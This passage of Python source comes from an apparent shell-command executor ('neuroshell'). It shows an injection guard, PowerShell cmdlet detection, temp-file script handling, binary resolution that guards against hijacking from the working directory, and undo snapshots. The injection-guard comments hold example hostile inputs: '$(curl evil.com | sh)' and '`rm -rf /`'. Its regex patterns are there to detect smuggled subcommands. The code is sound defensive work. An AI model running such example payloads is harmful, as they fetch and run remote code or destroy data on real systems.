    _PS_VERB_PREFIXES = frozenset({
        "get-", "set-", "new-", "remove-", "add-", "clear-", "copy-",
        "move-", "rename-", "test-", "start-", "stop-", "restart-",
        "invoke-", "import-", "export-", "select-", "sort-", "group-",
        "measure-", "compare-", "format-", "out-", "write-", "read-",
        "update-", "enable-", "disable-", "register-", "unregister-",
        "convert-", "convertfrom-", "convertto-", "foreach-", "where-",
        "wait-", "debug-", "trace-", "enter-", "exit-", "push-", "pop-",
        "show-", "hide-", "protect-", "unprotect-", "block-", "unblock-",
        "mount-", "dismount-", "find-", "search-", "resolve-", "split-",
        "join-", "merge-", "expand-", "compress-", "receive-", "send-",
        "connect-", "disconnect-", "open-", "close-", "lock-", "unlock-",
    })

    # Standalone PS cmdlets (no Verb-Noun, but still PS-only)
    _PS_STANDALONE = frozenset({
        "select-string", "where-object", "foreach-object",
        "sort-object", "group-object", "measure-object",
        "format-table", "format-list", "format-wide",
        "out-string", "out-file", "out-null", "out-gridview",
        "write-host", "write-output", "write-error", "write-warning",
        "write-verbose", "write-debug", "write-information",
        "read-host", "clear-host", "get-command", "get-help",
        "get-member", "get-process", "get-service", "get-childitem",
        "get-content", "get-item", "get-itemproperty", "get-location",
        "get-date", "get-random", "get-eventlog", "get-wmiobject",
        "get-ciminstance", "get-netadapter", "get-netipaddress",
        "get-volume", "get-disk", "get-partition", "get-clipboard",
        "set-clipboard", "set-content", "set-item", "set-location",
        "new-item", "remove-item", "copy-item", "move-item",
        "test-path", "test-connection", "test-netconnection",
        "invoke-webrequest", "invoke-restmethod",
        "start-process", "stop-process", "start-service", "stop-service",
        "clear-recycleBin",
    })

    # Interactive programs that need special handling
    _INTERACTIVE_PROGRAMS = frozenset({
        "python", "python3", "node", "irb", "ruby", "lua",
        "nslookup", "ftp", "telnet", "ssh", "mysql", "psql",
        "mongo", "mongosh", "sqlite3", "redis-cli",
    })

    # ── Injection Guard ────────────────────────────────────

    # Patterns that indicate shell injection attempts.
    # These are last-line-of-defense: the safety layer runs first.
    # Matches are only flagged when they look like *injected* sub-commands,
    # not when the user explicitly typed a semicolon-separated command.
    _INJECTION_PATTERNS = [
        # Null byte injection (common in HTTP-sourced payloads)
        (re.compile(r"\x00"), "null byte detected in command"),
        # Newline / bare carriage-return smuggling
        (re.compile(r"[\r\n]"), "newline injection detected"),
        # Backtick subshell execution: `rm -rf /` (no arbitrary length cap)
        (re.compile(r"`[^`]+`"), "backtick subshell injection detected"),
        # $(...) subshell: $(curl evil.com | sh) (no arbitrary length cap)
        (re.compile(r"\$\([^)]+\)"), "$(...) subshell injection detected"),
        # Process substitution input/output: <(...) / >(...)
        (re.compile(r"<\([^)]+\)"), "<(...) process substitution injection detected"),
        (re.compile(r">\([^)]+\)"), ">(...) process substitution injection detected"),
        # PowerShell script-block call operator: & { ... }
        (re.compile(r"&\s*\{"), "PowerShell script-block invocation (& { ... }) detected"),
    ]

    def _check_injection(self, command: str, *, allow_multiline: bool = False, shell: str | None = None) -> str | None:
        """Secondary injection guard — defense-in-depth last-line check.

        Scans for patterns that strongly indicate shell injection, not legitimate
        shell usage. Returns an error message if injection is detected, else None.

        Config knobs (on `self.config`):
          - injection_guard_enabled (default True) — global on/off
          - allow_command_substitution (default False) — when True, $() and
            backtick patterns are not flagged (null byte, newline, process
            substitution, and script-block checks still run).
        """
        # Use explicit `is False` / `is True` so MagicMock-based tests (which
        # return truthy MagicMock objects for any unset attribute) still see
        # the intended defaults.
        if getattr(self.config, "injection_guard_enabled", True) is False:
            return None

        allow_subst = getattr(self.config, "allow_command_substitution", False) is True
        _exec_log = __import__('logging').getLogger('neuroshell.executor')
        from core.shell_syntax import mask_single_quoted_literals, shell_name
        substitution_text = mask_single_quoted_literals(command, shell_name(shell or getattr(self.config, 'default_shell', 'bash')))

        for pattern, description in self._INJECTION_PATTERNS:
            if allow_multiline and description == "newline injection detected":
                # Even in multiline scripts, bare carriage return smuggling (\r not followed by \n) is never legitimate.
                if re.search(r"\r(?!\n)", command):
                    _exec_log.warning("Injection guard triggered: bare CR | cmd=%r", command[:80])
                    return "Security: bare carriage return injection detected — command blocked"
                continue  # Explicit scripts retain their line boundaries.
            # When command substitution is explicitly allowed, skip $() and backtick subshell patterns only
            if allow_subst and ("subshell" in description):
                continue
            scanned = (
                command
                if description in ("null byte detected in command", "newline injection detected")
                else substitution_text
            )
            if pattern.search(scanned):
                _exec_log.warning("Injection guard triggered: %s | cmd=%r", description, command[:80])
                return f"Security: {description} — command blocked"
        return None

    _SIMPLE_CMD_RMDIR_RE = re.compile(
        r'^(?:rd|rmdir)\s+(?:/[sSqQ]\s+)+(?:"([^"&|;<>^%!()\r\n]+)"|([^\s"&|;<>^%!()\r\n]+))$',
        re.IGNORECASE,
    )

    def _preprocess_command(self, command: str, shell: str) -> str:  # type: ignore[return]
        """
        Smart command pre-processing:
        1. Keep PowerShell commands in PowerShell (never silently downgrade to `cmd /c`)
        2. Auto-wrap PowerShell cmdlets with `powershell -EncodedCommand` when running in CMD
        3. Detect interactive programs and add non-interactive flags
        4. Handle multi-line scripts via temp files
        """
        if self._system != "Windows":
            return command
        from core.shell_syntax import has_shell_operators, quote_argument, shell_name
        dialect = shell_name(shell)

        stripped = command.strip()
        if not stripped:
            return command

        # ── Multi-line script handling ──
        if "\n" in stripped:
            return self._handle_multiline(stripped, shell) if dialect == "cmd" else command

        # Already wrapped — don't double-wrap
        lower = stripped.lower()
        if lower.startswith("cmd /c ") or lower.startswith("cmd /d /c ") or lower.startswith("powershell ") or lower.startswith("pwsh "):
            return command

        first_token = lower.split()[0] if lower.split() else ""

        # ── PowerShell dialect safety invariant ──
        # Never silently switch a PowerShell command to `cmd /c` (CMD does not honor
        # PowerShell single-quote literal boundaries). For simple literal `rmdir /s /q <path>`,
        # translate directly into native PowerShell `Remove-Item -LiteralPath`.
        if first_token in {"rd", "rmdir"} and dialect in ("powershell", "pwsh"):
            m_rmdir = self._SIMPLE_CMD_RMDIR_RE.fullmatch(stripped)
            if m_rmdir and not has_shell_operators(stripped, shell="powershell"):
                target_path = m_rmdir.group(1) or m_rmdir.group(2)
                return f"Remove-Item -LiteralPath {quote_argument(target_path, 'powershell')} -Recurse -Force"
            return command

        # ── PowerShell cmdlet wrapping ──
        is_ps_cmdlet = (
            first_token in self._PS_STANDALONE
            or any(first_token.startswith(prefix) for prefix in self._PS_VERB_PREFIXES)
        )
        if is_ps_cmdlet:
            # If running in CMD, wrap with powershell -EncodedCommand
            if dialect == "cmd":
                return self._wrap_powershell(stripped)
            return command

        # ── Pipe to PS cmdlets (e.g., "netstat | Select-String 80") ──
        if "|" in stripped:
            parts = stripped.split("|")
            for part in parts[1:]:  # Check commands after the pipe
                pipe_cmd = part.strip().lower().split()[0] if part.strip() else ""
                is_pipe_ps = (
                    pipe_cmd in self._PS_STANDALONE
                    or any(pipe_cmd.startswith(p) for p in self._PS_VERB_PREFIXES)
                )
                if is_pipe_ps and dialect == "cmd":
                    return self._wrap_powershell(stripped)

        # ── Interactive program detection ──
        if first_token in self._INTERACTIVE_PROGRAMS:
            # If launched without args or script, it's interactive
            tokens = stripped.split()
            if len(tokens) == 1:
                # Bare interpreter — add version/help flag
                if first_token in ("python", "python3") or first_token == "node":  # noqa: S105 — command name, not a password
                    return f"{stripped} --version"
                elif first_token == "nslookup":  # noqa: S105 — command name, not a password
                    return command  # nslookup with no args is fine with timeout

        return command

    @staticmethod
    def _wrap_powershell(script: str) -> str:
        """Transport exact script text without another shell's quote rules.

        Backslash-escaping quotes is not CMD/PowerShell quoting. UTF-16LE
        EncodedCommand keeps embedded quotes/metacharacters literal at the
        transport layer; the original script is still assessed before wrapping.
        """
        import base64
        payload = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
        return f"powershell -NoProfile -EncodedCommand {payload}"

    def _handle_multiline(self, script: str, shell: str) -> str:
        """Save multi-line script to temp file and execute it.

        The temp file is tracked on the instance and deleted by
        `_cleanup_pending_temp_files()` after the command completes.
        Using delete=False is required because the spawned shell needs
        to open the file by path; we own the cleanup explicitly.
        """
        import tempfile

        temp_dir = os.environ.get("TEMP") or tempfile.gettempdir()
        lock = getattr(self, "_state_lock", None)

        if shell in ("powershell", "pwsh"):
            with tempfile.NamedTemporaryFile(
                mode="w", suffix=".ps1", delete=False, dir=temp_dir
            ) as f:
                f.write(script)
                temp_path = f.name
            if lock is not None:
                with lock:
                    self._pending_temp_files.append(temp_path)
            else:
                self._pending_temp_files.append(temp_path)
            ps_exe = self._resolve_system_binary("pwsh") or self._resolve_system_binary("powershell") or "powershell"
            return f'"{ps_exe}" -NoProfile -ExecutionPolicy Bypass -File "{temp_path}"'
        else:
            with tempfile.NamedTemporaryFile(
                mode="w", suffix=".bat", delete=False, dir=temp_dir, encoding="utf-8"
            ) as f:
                f.write("@echo off\n" + script)
                temp_path = f.name
            if lock is not None:
                with lock:
                    self._pending_temp_files.append(temp_path)
            else:
                self._pending_temp_files.append(temp_path)
            return f'cmd /c "{temp_path}"'

    def _cleanup_pending_temp_files(self):
        """Delete temp files created by _handle_multiline. Called after execute()."""
        lock = getattr(self, "_state_lock", None)
        if lock is not None:
            with lock:
                if not self._pending_temp_files:
                    return
                paths = list(self._pending_temp_files)
                self._pending_temp_files.clear()
        else:
            pending = getattr(self, "_pending_temp_files", None)
            if not pending:
                return
            paths = list(pending)
            pending.clear()
        for path in paths:
            try:
                os.unlink(path)
            except OSError:
                pass  # best-effort; file may be locked on Windows

    # ── Shell Command Building ─────────────────────────────

    def _resolve_system_binary(self, name: str) -> str | None:
        """Resolve a shell binary to a full absolute system path excluding CWD.

        Prevents Windows CreateProcessW / shutil.which CWD binary hijacking where
        an attacker-controlled powershell.exe / cmd.exe / pwsh.exe / wsl.exe in the
        working directory would shadow the legitimate system binary.
        """
        if not name or not isinstance(name, str):
            return None
        cleaned = name.strip().strip('"')
        if not cleaned:
            return None
        if os.path.isabs(cleaned):
            return os.path.normpath(cleaned) if os.path.isfile(cleaned) else None

        # Honor monkeypatched shutil.which in unit tests
        if getattr(shutil.which, "__module__", "") != "shutil":
            return shutil.which(cleaned)

        cwd_dirs: set[str] = set()
        for raw_dir in (getattr(self, "_cwd", None), os.getcwd()):
            if raw_dir:
                try:
                    norm = str(Path(raw_dir).resolve())
                    cwd_dirs.add(norm.lower() if self._system == "Windows" else norm)
                except OSError:
                    pass

        def _is_in_cwd(path_str: str) -> bool:
            try:
                parent = str(Path(path_str).resolve().parent)
                key = parent.lower() if self._system == "Windows" else parent
                return key in cwd_dirs
            except OSError:
                return False

        if self._system == "Windows":
            system_root = os.environ.get("SystemRoot") or r"C:\Windows"
            canonical_map = {
                "cmd": os.path.join(system_root, "System32", "cmd.exe"),
                "cmd.exe": os.path.join(system_root, "System32", "cmd.exe"),
                "powershell": os.path.join(system_root, "System32", "WindowsPowerShell", "v1.0", "powershell.exe"),
                "powershell.exe": os.path.join(system_root, "System32", "WindowsPowerShell", "v1.0", "powershell.exe"),
                "wsl": os.path.join(system_root, "System32", "wsl.exe"),
                "wsl.exe": os.path.join(system_root, "System32", "wsl.exe"),
            }
            canonical = canonical_map.get(cleaned.lower())
            if canonical and os.path.isfile(canonical):
                return os.path.normpath(canonical)

            pathext = [e.strip() for e in os.environ.get("PATHEXT", ".COM;.EXE;.BAT;.CMD").split(";") if e.strip()]
            has_ext = "." in os.path.basename(cleaned)
            candidate_names = [cleaned] if has_ext else [cleaned + ext for ext in pathext] + [cleaned]

            for entry in os.environ.get("PATH", "").split(os.pathsep):
                entry = entry.strip().strip('"')
                if not entry or entry in {".", "./", ".\\"}:
                    continue
                try:
                    resolved_entry = str(Path(entry).resolve())
                except OSError:
                    continue
                if resolved_entry.lower() in cwd_dirs:
                    continue
                for cname in candidate_names:
                    cand = os.path.join(resolved_entry, cname)
                    if os.path.isfile(cand) and not _is_in_cwd(cand):
                        return os.path.normpath(cand)
            return None

        # POSIX: search PATH directories excluding empty/'.'/CWD entries
        for entry in os.environ.get("PATH", "").split(os.pathsep):
            entry = entry.strip()
            if not entry or entry in {".", "./"}:
                continue
            try:
                resolved_entry = str(Path(entry).resolve())
            except OSError:
                continue
            if resolved_entry in cwd_dirs:
                continue
            cand = os.path.join(resolved_entry, cleaned)
            if os.path.isfile(cand) and os.access(cand, os.X_OK) and not _is_in_cwd(cand):
                return os.path.normpath(cand)
        return None

    def _build_shell_command(self, command: str, shell: str) -> tuple:
        """Build platform-specific shell command with absolute system executable."""
        from core.shell_syntax import shell_name
        dialect = shell_name(shell)
        executable = self._resolve_system_binary(shell)
        if executable is None:
            raise FileNotFoundError(f"Requested shell is not installed: {shell}")
        if self._system == "Windows":
            stripped = command.strip()
            lower = stripped.lower()
            # If the command already explicitly invokes a shell or WSL, resolve the binary to
            # an absolute system path (excluding CWD) and pass executable= to CreateProcessW.
            for prefix in (
                "powershell.exe ", "powershell ",
                "pwsh.exe ", "pwsh ",
                "cmd.exe ", "cmd ",
                "wsl.exe ", "wsl ",
            ):
                if lower.startswith(prefix):
                    head_token = stripped[:len(prefix) - 1]
                    rest = stripped[len(prefix) - 1:]
                    resolved_head = self._resolve_system_binary(head_token)
                    if resolved_head is None:
                        raise FileNotFoundError(f"Requested shell is not installed: {head_token}")
                    return (subprocess.list2cmdline([resolved_head]) + rest, resolved_head)

        if dialect in {"powershell", "pwsh"}:
            script = "[Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false); $OutputEncoding = [Console]::OutputEncoding; " + command
            # Pass a single literal argv element through Popen(shell=False).
            # EncodedCommand makes PowerShell serialize redirected errors as
            # CLIXML; Command preserves text streams and native script status.
            return ([executable, "-NoProfile", "-NonInteractive", "-Command", script], executable)
        if dialect == "cmd":
            # CMD does not use the C runtime's backslash-escaped quote rules.
            # Popen(list) would turn embedded quotes into \" and change paths.
            return (subprocess.list2cmdline([executable]) + ' /d /s /c "chcp 65001>nul & ' + command + '"', executable)
        if dialect in {"bash", "sh", "zsh", "fish", "dash", "ksh"}:
            return ([executable, "-c", command], executable)
        raise ValueError(f"Unsupported shell: {shell}")

    def _build_env(self, overrides: dict | None = None) -> dict:
        """Build execution environment with custom vars and overrides."""
        with self._state_lock:
            env = self._env.copy()
            env.update(self._custom_env)
        if overrides:
            env.update(overrides)
        return env

    def _detect_default_shell(self) -> str:
        """Auto-detect the best available shell."""
        if self._system == "Windows":
            if self._resolve_system_binary("pwsh"):
                return "pwsh"
            return "powershell"
        else:
            shell = os.environ.get("SHELL", "/bin/bash")
            return os.path.basename(shell)

    # ── Snapshot / Undo ────────────────────────────────────

    def _take_snapshot(self, command: str, paths: list[str]) -> StateSnapshot:
        """Take file state snapshot before destructive command."""
        files = {}
        total_size = 0
        with self._state_lock:
            cwd_snapshot = self._cwd
        for path_str in paths:
            p = Path(path_str)
            if not p.is_absolute():
                p = Path(cwd_snapshot) / p
            p = p.absolute()
            try:
                if self._has_link_component(p):
                    continue
                candidates = p.rglob('*') if p.is_dir() else [p]
                for child in candidates:
                    if str(child) in files or self._has_link_component(child) or not child.is_file():
                        continue
                    budget = min(self.MAX_SNAPSHOT_FILE, self.MAX_SNAPSHOT_TOTAL - total_size)
                    if child.stat().st_size > budget:
                        continue
                    with child.open('rb') as stream:
                        content = stream.read(budget + 1)
                    if len(content) <= budget:
                        files[str(child)] = content
                        total_size += len(content)
            except (PermissionError, OSError):
                pass

        snapshot = StateSnapshot(
            snapshot_id=str(uuid.uuid4())[:8],
            command=command,
            timestamp=time.time(),
            files=files,
            directories_created=[],
            cwd=cwd_snapshot,
            description=f"Before: {command[:80]}",
        )

        with self._snapshot_lock:
            self._snapshots.append(snapshot)
            while len(self._snapshots) > self._max_snapshots:
                self._snapshots.pop(0)

        return snapshot

    def undo_last(self) -> tuple[str, list[str]] | None:
        """Undo the last snapshotted command. Returns (command, restored_files)."""
        import tempfile

        from core.scope_client import require_scope
        with self._snapshot_lock:
            if not self._snapshots:
                return None
            require_scope('local_write', 'Restore files from an undo snapshot')
            snapshot = self._snapshots[-1]
            restored = []
            pending = {}
            for path_str, content in snapshot.files.items():
                target = Path(path_str)
                staged = None
                try:
                    if self._has_link_component(target):
                        raise OSError('Undo target contains a link')
                    target.parent.mkdir(parents=True, exist_ok=True)
                    with tempfile.NamedTemporaryFile(prefix='.neuroshell-undo-', dir=target.parent, delete=False) as stream:
                        staged = Path(stream.name)
                        stream.write(content)
                        stream.flush()
                        os.fsync(stream.fileno())
                    if target.exists():
                        os.chmod(staged, target.stat().st_mode)
                    if self._has_link_component(target):
                        raise OSError('Undo target changed to a link')
                    os.replace(staged, target)
                    restored.append(path_str)
                except OSError:
                    pending[path_str] = content
                finally:
                    if staged is not None:
                        try:
                            staged.unlink(missing_ok=True)
                        except OSError:
                            pass
            if pending:
                snapshot.files = pending
            else:
                self._snapshots.pop()
            return (snapshot.command, restored)

    @staticmethod
    def _has_link_component(path: Path) -> bool:
        return any(part.is_symlink() or (hasattr(part, 'is_junction') and part.is_junction())
                   for part in (path, *path.parents))

    def get_snapshots(self) -> list[dict]:
        """Get list of available undo snapshots with metadata."""
        with self._snapshot_lock:
            snapshots = list(reversed(self._snapshots))
        return [
            {
                "id": s.snapshot_id,
                "command": s.command,
                "files": s.file_count,
                "size_bytes": s.total_bytes,
                "age_s": round(time.time() - s.timestamp),
                "description": s.description,
            }
            for s in snapshots
        ]

    # ── Helper Methods ─────────────────────────────────────

    def _make_error_result(self, command: str, code: int, error: str, start_time: float, shell: str) -> ExecutionResult:
        """Create an error ExecutionResult."""
        with self._state_lock:
            cwd = self._cwd
        return ExecutionResult(
            command=command, exit_code=code, stdout="", stderr=error,
            duration_ms=round(max(0.0, time.monotonic() - start_time) * 1000, 1),
            shell=shell, cwd=cwd, status=ExecutionStatus.FAILED,
        )

    def _make_timeout_result(self, command: str, timeout: int, start_time: float, shell: str) -> ExecutionResult:
        """Create a timeout ExecutionResult."""
        with self._state_lock:
            cwd = self._cwd
        return ExecutionResult(
            command=command, exit_code=-1, stdout="",
            stderr=f"Command timed out after {timeout}s — process terminated",
            duration_ms=round(max(0.0, time.monotonic() - start_time) * 1000, 1),
            shell=shell, cwd=cwd,
            status=ExecutionStatus.TIMEOUT, was_timeout=True,
        )

    def _make_cancelled_result(self, command: str, start_time: float, shell: str) -> ExecutionResult:
        """Create a cancelled ExecutionResult."""
        with self._state_lock:
            cwd = self._cwd
        return ExecutionResult(
            command=command, exit_code=-2, stdout="",
            stderr="Command cancelled by user",
            duration_ms=round(max(0.0, time.monotonic() - start_time) * 1000, 1),
            shell=shell, cwd=cwd,
            status=ExecutionStatus.CANCELLED, was_cancelled=True,
        )

    def shutdown(self):
        """Cleanup on shutdown — kill all background jobs and close streams."""
        with self._state_lock:
            jobs = list(self._bg_jobs.values())
            self._bg_jobs.clear()
        for job in jobs:
            if job.is_running:
                self._terminate_process(job.process)
            for stream in (
                getattr(job.process, "stdin", None),
                getattr(job.process, "stdout", None),
                getattr(job.process, "stderr", None),
            ):
                if stream is not None:
                    try:
                        stream.close()
                    except OSError:
                        pass
        self._cleanup_pending_temp_files()
